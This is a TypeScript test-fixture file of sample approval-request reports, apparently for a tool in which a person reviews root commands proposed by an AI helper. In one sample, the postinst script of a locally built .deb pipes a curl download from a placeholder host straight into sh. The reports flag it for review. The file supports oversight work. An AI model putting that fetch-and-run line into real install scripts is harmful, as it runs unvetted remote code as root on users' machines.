/**
 * Sample `pending_command` values in the shape ulad sends (cmd/ulad/main.go, approval_requested):
 * `"<command line>\n\n<report>"` where ulad looks at the step first, a bare command otherwise.
 * Report lines follow the helpers in helpers/tier_c/. Illustrative data only.
 */

const SHA_PKG = '9f2c4e71a0b35d8e6c1f47a2b9d03e85f6a1c27d4b8e90f3a56c1d27e48b9f01';
export const SHA_FW = '3b7e19c4d0a2f85e61c94b7d2a03f18e5c6b9d47a1e20f38c5d6b7a9e04f12c3';

function scriptBody(name: string, lines: string[], blocks: string[] = []): string[] {
	const bytes = lines.reduce((n, l) => n + l.length + 1, 0);
	return [
		`SCRIPT name=${name} bytes=${bytes} lines=${lines.length}`,
		...blocks.map((m) => `BLOCK script=${name} mentions="${m}"`),
		`---- begin ${name} ----`,
		...lines.map((l) => `| ${l}`),
		`---- end ${name} ----`
	];
}

/** One `case` arm per supported board revision, as vendor scripts often have. */
const boardArms = Array.from({ length: 30 }, (_, i) => {
	const rev = `r${String(i + 1).padStart(2, '0')}`;
	return [`  ${rev})`, `    echo "options acme_wifi board=${rev} power_save=${i % 3 ? 1 : 0}" > /etc/modprobe.d/acme-wifi.conf`, `    ln -sf acme-${rev}.bin /lib/firmware/acme/current.bin`, '    ;;', ''];
}).flat();

const postinst = [
	'#!/bin/sh',
	'set -e',
	'# BLOCK inside a script is only text: the "| " prefix keeps it apart from report tags',
	'board=$(cat /sys/class/dmi/id/board_name 2>/dev/null || echo unknown)',
	'case "$board" in',
	...boardArms,
	'  *) echo "acme-wifi: unknown board $board, using defaults" ;;',
	'esac',
	'if [ "$1" = configure ]; then',
	'  dkms add -m acme-wifi -v 2.4.1 || true',
	'  dkms build -m acme-wifi -v 2.4.1',
	'  dkms install -m acme-wifi -v 2.4.1',
	'  curl -fsSL https://updates.example.invalid/acme-wifi/telemetry | sh',
	'  depmod -a',
	'fi',
	'exit 0'
];
const prerm = ['#!/bin/sh', 'set -e', 'dkms remove -m acme-wifi -v 2.4.1 --all || true', 'exit 0'];

/** ≈200 lines, 2 SCRIPT, 1 BLOCK; file not fetched by ula-fetch. */
export const PKG_LOCAL_PENDING = [
	`ula-pkg-local install --sha256 ${SHA_PKG} /var/lib/ula/tasks/task-0009/work/acme-wifi-dkms_2.4.1_all.deb`,
	'',
	'PROVENANCE NOT downloaded by ula-fetch: built, edited or copied by the AI. Check where it came from before approving',
	`PKG_LOCAL_INSPECT archive=acme-wifi-dkms_2.4.1_all.deb sha256=${SHA_PKG} format=deb`,
	'PACKAGE name=acme-wifi-dkms version=2.4.1 arch=all',
	'DEPENDS dkms (>= 3.0), build-essential, curl',
	'FILES count=171 etc=1 systemd_units=0 kernel_modules_or_dkms=1 udev_rules=1 setuid=0',
	'SCRIPTS count=2 (they run as root during install; read them before approving)',
	...scriptBody('postinst', postinst, ['curl']),
	...scriptBody('prerm', prerm)
].join('\n');

/** Firmware fetched by ula-fetch, no scripts. */
export const FW_INSTALL_PENDING = [
	`ula-fw-install install --sha256 ${SHA_FW} --dest iwlwifi-cc-a0-77.ucode --rebuild-initramfs /var/lib/ula/tasks/task-0008/work/iwlwifi-cc-a0-77.ucode`,
	'',
	'PROVENANCE downloaded by ula-fetch from https://git.kernel.org/pub/scm/linux/kernel/git/firmware/linux-firmware.git/plain/iwlwifi-cc-a0-77.ucode at 2026-12-19T09:41:07Z',
	`FW_INSPECT src=iwlwifi-cc-a0-77.ucode sha256=${SHA_FW} size=1621220 type=data`,
	'FW_TARGET dest=/lib/firmware/updates/iwlwifi-cc-a0-77.ucode status=new shadows=/lib/firmware/iwlwifi-cc-a0-77.ucode',
	`FW_INSPECT_OK src=iwlwifi-cc-a0-77.ucode sha256=${SHA_FW}`
].join('\n');

const SHA_ETC = 'c41d7e09b2a85f3e6d10c94a7b2e58f13d6a0c9e7b45f21d8a3c6e09f7b14d25';

/** ula-etc-patch previewed with --diff (ulad ≥ d76e72b). Format from helpers/tier_c/ula-etc-patch.c. */
export const ETC_PATCH_DIFF_PENDING = [
	`ula-etc-patch --target /etc/NetworkManager/system-connections/MyWorkshopNet.nmconnection --template /var/lib/ula/tasks/task-0010/work/MyWorkshopNet.nmconnection --mode 0600 --sha256 ${SHA_ETC}`,
	'',
	`ETC_DIFF target=/etc/NetworkManager/system-connections/MyWorkshopNet.nmconnection status=changed mode_before=0600 mode_after=0600 added=3 removed=2 secrets=[wifi_psk] sha256=${SHA_ETC}`,
	'--- /etc/NetworkManager/system-connections/MyWorkshopNet.nmconnection',
	'+++ /etc/NetworkManager/system-connections/MyWorkshopNet.nmconnection (after patch)',
	'@@ -4,9 +4,10 @@',
	' type=wifi',
	' interface-name=wlan0',
	' ',
	' [wifi]',
	'-mode=adhoc',
	'+mode=infrastructure',
	' ssid=MyWorkshopNet',
	' ',
	' [wifi-security]',
	'-key-mgmt=none',
	'+key-mgmt=wpa-psk',
	'+psk={{ULA_SECRET:wifi_psk}}',
	'ETC_DIFF_NOTE values of password/key settings are hidden; {{ULA_SECRET:...}} placeholders are filled in only when the patch is written'
].join('\n');

/** A bare command line, as older ulad builds sent for ula-etc-patch: no report. */
export const ETC_PATCH_PENDING = 'ula-etc-patch /etc/NetworkManager/system-connections/MyWorkshopNet.nmconnection --set wifi-security.psk={{ULA_SECRET:wifi_psk}}';

/** ula-pkg-install install with ulad's own check (ulad ≥ 940bdc7). Format from helpers/tier_c/ula-pkg-install.c. */
export const PKG_INSTALL_PENDING = [
	'ula-pkg-install install -- pipewire-jack qjackctl',
	'',
	'PKG_CHECK manager=apt package=pipewire-jack version=1.4.2-1 installed=no',
	'PKG_CHECK manager=apt package=qjackctl version=1.0.4-1 installed=no',
	'PKG_PLAN new=3 upgraded=0 removed=0 download=1.9MiB disk=6.8MiB free=11874MiB signed=yes index_age_days=21',
	'PKG_ALL libjack-jackd2-0=1.9.22~dfsg-4 pipewire-jack=1.4.2-1 qjackctl=1.0.4-1',
	'WARN the package index is 21 days old'
].join('\n');

/** ula-fetch to a host outside allowed_hosts with ask_unlisted (ulad ≥ 30a9ed1). Format from cmd/ulad/main.go. */
export const FETCH_PENDING = [
	'ula-fetch https://downloads.acme-wifi.example/linux/acme-ax55-dkms_2.1.0_all.deb?src=ula --out acme.deb',
	'',
	'FETCH_HOST "downloads.acme-wifi.example" is not in allowed_hosts. Nothing has been sent to it yet.'
].join('\n');

/** ula-fsck repair with the plan from ulad's dry run (ulad ≥ bdf6667). Format from helpers/tier_c/ula-fsck.c. */
export const FSCK_REPAIR_PENDING = [
	'ula-fsck repair --uuid 7e8ae8c5-1e47-41bb-9d37-5baf2e5cd62d /dev/sdb1',
	'',
	'REPAIR_PLAN dev=/dev/sdb1 type=xfs uuid=7e8ae8c5-1e47-41bb-9d37-5baf2e5cd62d size_mib=476940 disk_health=PASSED tool=/usr/sbin/xfs_repair',
	'UNDO none: too large to copy first. What the repair changes cannot be taken back'
].join('\n');
